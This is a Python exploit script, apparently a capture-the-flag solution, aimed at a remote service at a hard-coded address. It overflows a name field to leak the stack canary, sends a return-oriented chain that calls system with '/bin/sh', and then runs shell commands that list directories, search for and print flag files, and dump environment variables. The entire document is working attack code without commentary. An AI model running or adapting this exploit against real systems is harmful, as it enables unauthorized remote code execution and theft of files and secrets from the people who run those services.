#!/usr/bin/env python3
import socket, struct, sys, time

HOST, PORT = "169.58.126.107", 5003
GADGET = 0x4DF9E
DO_SYSTEM = 0x10F6A
BIN_SH = 0x52AB8
p64 = lambda x: struct.pack("<Q", x)

s = socket.create_connection((HOST, PORT), timeout=10)
buf = b""
def recv_until(m, t=10):
    global buf
    end = time.time() + t
    while m not in buf and time.time() < end:
        try:
            s.settimeout(max(0.1, end - time.time()))
            d = s.recv(4096)
        except socket.timeout:
            break
        if not d:
            break
        buf += d
    i = buf.index(m) + len(m)
    out, buf = buf[:i], buf[i:]
    return out

recv_until(b"Enter your name: ")
s.sendall(b"A" * 65)
recv_until(b"Hello, ")
marker = b"Leave a message for the vault keeper: "
leak = recv_until(marker)[:-len(marker)]
canary = b"\x00" + leak[65:72]
print("[+] canary", canary.hex())

chain = b"B" * 64 + canary + p64(0xDEADBEEF) + p64(GADGET)
chain += p64(0) * 3 + p64(BIN_SH) + p64(0) + p64(DO_SYSTEM)
s.sendall(chain)
time.sleep(0.4)
cmds = ("echo MARKER; id; pwd; ls -la /; ls -la .; ls -la ~ 2>/dev/null; "
        "find / -maxdepth 4 -iname '*flag*' 2>/dev/null; "
        "cat /flag* /home/*/flag* /root/flag* ./flag* 2>/dev/null; "
        "env; exit\n")
s.sendall(cmds.encode())
time.sleep(2)
s.settimeout(3)
out = b""
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except socket.timeout:
    pass
sys.stdout.write(out.decode("latin-1", "replace"))
